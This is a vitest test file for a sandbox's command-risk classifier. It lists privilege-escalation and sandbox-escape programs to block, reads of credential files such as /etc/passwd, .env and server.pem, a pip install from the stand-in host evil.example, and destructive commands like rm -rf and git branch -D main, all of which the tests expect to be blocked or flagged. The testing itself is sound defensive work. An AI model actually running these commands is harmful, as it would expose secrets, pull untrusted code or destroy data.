import { describe, expect, it } from "vitest";
import { classifyCommand, commandLine, programName } from "../src/commands.js";

const verdict = (program: string, ...args: string[]) => {
  const v = classifyCommand({ program, args });
  return "blocked" in v ? "blocked" : v.risk;
};

describe("command risk rules", () => {
  it("blocks privileges, the sandbox itself and system control, whatever the path or extension", () => {
    for (const p of ["sudo", "/usr/bin/sudo", "SUDO.EXE", "su", "doas", "pkexec", "bwrap", "unshare", "nsenter", "chroot", "mount", "docker", "systemctl", "apt-get", "powershell", "crontab", "iptables"]) {
      expect(verdict(p, "x"), p).toBe("blocked");
    }
  });

  it("blocks paths that leave the workspace or name protected files, in any argument", () => {
    expect(verdict("cat", "../secret.txt")).toBe("blocked");
    expect(verdict("cat", "/etc/passwd")).toBe("blocked");
    expect(verdict("cat", "C:\\Windows\\win.ini")).toBe("blocked");
    expect(verdict("cat", "~/.bashrc")).toBe("blocked");
    expect(verdict("cat", ".env")).toBe("blocked");
    expect(verdict("cat", "config/.ENV.local")).toBe("blocked");
    expect(verdict("python3", "x.py", "--out=../x")).toBe("blocked");
    expect(verdict("cat", "keys/server.pem")).toBe("blocked");
    expect(verdict("git", "--git-dir=.git", "log")).toBe("blocked");
    expect(verdict("../bin/tool")).toBe("blocked");
    expect(verdict("/usr/bin/python3", "app.py")).toBe("blocked");
  });

  it("calls reading safe", () => {
    expect(verdict("ls", "-la")).toBe("safe");
    expect(verdict("python3", "--version")).toBe("safe");
    expect(verdict("python", "-V")).toBe("safe");
    expect(verdict("git", "status")).toBe("safe");
    expect(verdict("git", "log", "--oneline")).toBe("safe");
    expect(verdict("pip", "list")).toBe("safe");
    expect(verdict(".venv/bin/pip", "freeze")).toBe("safe");
    expect(verdict("find", ".", "-name", "*.py")).toBe("safe");
  });

  it("calls ordinary work in the workspace normal", () => {
    expect(verdict("python3", "app.py")).toBe("normal");
    expect(verdict(".venv/bin/python", "app.py")).toBe("normal");
    expect(verdict("python3.12", "-m", "venv", ".venv")).toBe("normal");
    expect(verdict("python3", "-m", "pytest", "-q")).toBe("normal");
    expect(verdict("pytest")).toBe("normal");
    expect(verdict(".venv/bin/pip", "install", "flask")).toBe("normal");
    expect(verdict("pip", "install", "-r", "requirements.txt")).toBe("normal");
    expect(verdict("python3", "-m", "pip", "install", "requests==2.32.3")).toBe("normal");
    expect(verdict("npm", "test")).toBe("normal");
    expect(verdict("mkdir", "-p", "src/app")).toBe("normal");
  });

  it("calls everything else risky", () => {
    expect(verdict("python3", "-c", "print(1)")).toBe("risky");
    expect(verdict("python3")).toBe("risky");
    expect(verdict("node", "-e", "1")).toBe("risky");
    expect(verdict("sh", "-c", "ls")).toBe("risky");
    expect(verdict("bash", "script.sh")).toBe("risky");
    expect(verdict("env", "python3", "app.py")).toBe("risky");
    expect(verdict("rm", "-rf", "build")).toBe("risky");
    expect(verdict("curl", "https://example.com")).toBe("risky");
    expect(verdict("git", "commit", "-m", "x")).toBe("risky");
    expect(verdict("git", "branch", "-D", "main")).toBe("risky");
    expect(verdict("find", ".", "-delete")).toBe("risky");
    expect(verdict("find", ".", "-exec", "rm", "{}", ";")).toBe("risky");
    expect(verdict("pip", "install", "git+https://example.com/x.git")).toBe("risky");
    expect(verdict("pip", "install", "--index-url", "https://evil.example/simple", "x")).toBe("risky");
    expect(verdict("pip", "uninstall", "flask")).toBe("risky");
    expect(verdict("python3", "-m", "http.server")).toBe("risky");
    expect(verdict("make")).toBe("risky");
    expect(verdict("./run-me")).toBe("risky");
  });

  it("names programs without folders, extensions or versions, and shows command lines plainly", () => {
    expect(programName(".venv/Scripts/python.exe")).toBe("python");
    expect(programName("/x/python3.12")).toBe("python3");
    expect(programName("pip3.11")).toBe("pip3");
    expect(commandLine({ program: "python3", args: ["app.py", "hello world", "--n=2"] })).toBe('python3 app.py "hello world" --n=2');
  });
});
